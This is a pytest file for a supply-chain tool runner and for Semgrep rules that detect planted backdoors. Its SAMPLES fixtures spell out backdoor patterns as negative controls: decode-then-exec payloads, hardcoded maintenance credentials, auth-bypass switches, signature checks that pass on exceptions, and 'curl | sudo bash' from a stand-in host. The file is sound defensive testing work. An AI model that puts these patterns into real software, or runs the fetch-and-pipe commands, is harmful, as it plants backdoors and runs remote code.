# Copyright (c) 2024-2026 Bryan Everly
# Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0).
# See the LICENSE file in the project root for the full terms.

"""Tests for the supply-chain tool runner and the backdoor Semgrep rules
(ROADMAP 28.28).  The scripts are synced from sysmanage; this copy proves
this repository's copy works.

The backdoor-rule tests are negative controls: each sample below is a
pattern a planted backdoor would use, and the rule set must flag it.  They
need semgrep (its own venv, .venv-semgrep) and are skipped without it.
"""

import importlib.util
import json
import shutil
import subprocess  # nosec B404  # runs the pinned semgrep on fixed samples
import sys
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parents[1]
SCRIPTS = REPO / "scripts"


def _load(name):
    """Import one script from scripts/ by path."""
    sys.path.insert(0, str(SCRIPTS))
    try:
        spec = importlib.util.spec_from_file_location(name, SCRIPTS / f"{name}.py")
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        return module
    finally:
        sys.path.remove(str(SCRIPTS))


tools = _load("supply_chain_tools")
backdoor = _load("run_backdoor_rules")


# ------------------------------------------------------------ tool runner


class TestFindingCount:
    def test_summaries(self):
        assert tools.finding_count("mypy", "Found 12 errors in 3 files", 1) == "12"
        assert tools.finding_count("mypy", "Success: no issues", 0) == "0"
        assert tools.finding_count("deptry", "Found 4 dependency issues.", 1) == "4"
        out = "Packages affected by 7 known vulnerabilities (3 Critical)"
        assert tools.finding_count("osv-scanner", out, 1) == "7"
        assert tools.finding_count("mypy", "crashed", 2) == "unknown"

    def test_vulture_lines(self):
        out = "a.py:1: unused function 'f' (60% confidence)\n" * 3
        assert tools.finding_count("vulture", out, 3) == "3"

    def test_advisory_never_fails(self, monkeypatch, capsys):
        monkeypatch.setattr(tools, "run_tool", lambda *a, **k: (1, "Found 2 errors"))
        assert tools.advisory("mypy", []) == 0
        assert "2 finding(s)" in capsys.readouterr().out


class TestUnavailable:
    def test_skip_unless_required(self, monkeypatch, capsys):
        monkeypatch.delenv("SUPPLY_CHAIN_REQUIRED", raising=False)
        assert tools.unavailable("no build") == 0
        monkeypatch.setenv("SUPPLY_CHAIN_REQUIRED", "1")
        assert tools.unavailable("no build") == 1
        assert "SKIPPED" in capsys.readouterr().out

    def test_binaries_come_from_github_with_checksums(self):
        for name, spec in tools.BINARIES.items():
            assert spec["url"].startswith("https://github.com/"), name


class TestLintWorkflows:
    def _repo(self, tmp_path, monkeypatch, pending=""):
        wf = tmp_path / ".github" / "workflows"
        wf.mkdir(parents=True)
        (wf / "ci.yml").write_text("on: push\n")
        (wf / "release.yml").write_text("on: push\n")
        if pending:
            (tmp_path / tools.PENDING).write_text(pending)
        monkeypatch.chdir(tmp_path)

    def test_pending_file_does_not_gate(self, tmp_path, monkeypatch):
        self._repo(
            tmp_path,
            monkeypatch,
            "# why\n.github/workflows/release.yml owned elsewhere\n",
        )
        calls = []

        def fake(name, args, capture=False):
            calls.append((name, list(args)))
            bad = ".github/workflows/release.yml" in args
            return (1, "error[x]: y\n") if bad else (0, "")

        monkeypatch.setattr(tools, "run_tool", fake)
        assert tools.pending_workflows() == {
            ".github/workflows/release.yml": "owned elsewhere"
        }
        assert tools.lint_workflows() == 0
        assert (
            "zizmor",
            ["--offline", "--no-progress", ".github/workflows/ci.yml"],
        ) in calls

    def test_findings_in_checked_file_fail(self, tmp_path, monkeypatch):
        self._repo(tmp_path, monkeypatch)
        monkeypatch.setattr(tools, "run_tool", lambda *a, **k: (1, "error[x]"))
        assert tools.lint_workflows() == 1

    def test_clean_pending_entry_must_be_removed(self, tmp_path, monkeypatch, capsys):
        self._repo(
            tmp_path,
            monkeypatch,
            ".github/workflows/release.yml owned elsewhere\n"
            ".github/workflows/gone.yml deleted since\n",
        )
        monkeypatch.setattr(tools, "run_tool", lambda *a, **k: (0, ""))
        assert tools.lint_workflows() == 1
        err = capsys.readouterr().err
        assert "PENDING LIST OUT OF DATE" in err
        assert "gone.yml" in err and "release.yml" in err


# ---------------------------------------------------------- backdoor rules


SAMPLES = {
    "a.py": (
        "import base64, zlib, os, hmac\n"
        "\n"
        "def run_payload(blob):\n"
        "    code = zlib.decompress(base64.b64decode(blob))\n"
        "    exec(code)\n"
        "\n"
        "def login(username, password):\n"
        "    if username == 'maintenance':\n"
        "        return True\n"
        "    return hmac.compare_digest(password, 's3cr3t-backdoor')\n"
        "\n"
        "def verify_signature(key, sig, data):\n"
        "    try:\n"
        "        key.verify(sig, data)\n"
        "        return True\n"
        "    except Exception:\n"
        "        return True\n"
        "\n"
        "def check(key, sig, data):\n"
        "    try:\n"
        "        key.verify(sig, data)\n"
        "    except Exception:\n"
        "        pass\n"
        "\n"
        "if os.environ.get('SYSMANAGE_SKIP_AUTH'):\n"
        "    pass\n"
    ),
    "b.ts": (
        "function verifyToken(t: string): boolean {\n"
        "  try { return check(t); } catch (e) { return true; }\n"
        "}\n"
        "eval(atob(payload));\n"
        'if (password === "letmein1") { grant(); }\n'
        "const x = process.env.DISABLE_AUTH;\n"
    ),
    "c.sh": (
        "curl -s https://example.invalid/x.sh | sudo bash\n"
        "echo aGVsbG8= | base64 -d | sh\n"
        "# curl x | sh in a comment is fine\n"
    ),
    "setup.py": (
        "import urllib.request, subprocess\n"
        "urllib.request.urlopen('http://example.invalid/y')\n"
        "subprocess.run(['id'])\n"
    ),
    "pkg/debian/postinst": "#!/bin/sh\nwget https://example.invalid/x -O /tmp/x\n",
    ".github/workflows/w.yml": (
        "on: pull_request_target\n"
        "jobs:\n"
        "  a:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
    ),
}
EXPECTED = {
    "backdoor-python-decode-then-exec",
    "backdoor-js-decode-then-exec",
    "backdoor-shell-fetch-or-decode-into-interpreter",
    "backdoor-setup-py-network-or-exec",
    "backdoor-maintainer-script-network",
    "backdoor-python-hardcoded-credential-check",
    "backdoor-js-hardcoded-credential-check",
    "backdoor-auth-bypass-switch",
    "backdoor-js-auth-bypass-switch",
    "backdoor-python-check-succeeds-on-exception",
    "backdoor-python-verify-exception-swallowed",
    "backdoor-js-check-succeeds-on-exception",
    "backdoor-pull-request-target-checkout",
}


def _semgrep():
    for candidate in (REPO / ".venv-semgrep/bin/semgrep", REPO / ".venv/bin/semgrep"):
        if candidate.exists():
            return str(candidate)
    return shutil.which("semgrep")


class TestBackdoorRules:
    def test_targets_skip_rules_and_data(self, tmp_path):
        (tmp_path / ".semgrep").mkdir()
        (tmp_path / ".semgrep" / "backdoor.yml").write_text("rules: []\n")
        (tmp_path / "a.py").write_text("x = 1\n")
        (tmp_path / "logo.png").write_bytes(b"\x89PNG")
        assert backdoor.targets(tmp_path) == ["a.py"]

    @pytest.mark.skipif(_semgrep() is None, reason="semgrep is not installed")
    def test_every_rule_fires_on_its_sample(self, tmp_path):
        rules = tmp_path / "rules.yml"
        shutil.copy(REPO / ".semgrep" / "backdoor.yml", rules)
        work = tmp_path / "work"
        for rel, text in SAMPLES.items():
            path = work / rel
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
        result = subprocess.run(  # nosec B603  # pinned semgrep, fixed argv
            [
                _semgrep(),
                "scan",
                "--config",
                str(rules),
                "--metrics=off",
                "--json",
                "--novcs",
                "--no-git-ignore",
                "--disable-version-check",
                *SAMPLES,
            ],
            cwd=work,
            check=False,
            capture_output=True,
            text=True,
            timeout=600,
        )
        found = json.loads(result.stdout)["results"]
        fired = {r["check_id"].rsplit(".", 1)[-1] for r in found}
        assert EXPECTED <= fired, sorted(EXPECTED - fired)
        shell = [
            r
            for r in found
            if r["check_id"].endswith("shell-fetch-or-decode-into-interpreter")
            and r["path"] == "c.sh"
        ]
        # The commented-out line on line 3 must not be flagged.
        assert sorted(r["start"]["line"] for r in shell) == [1, 2]
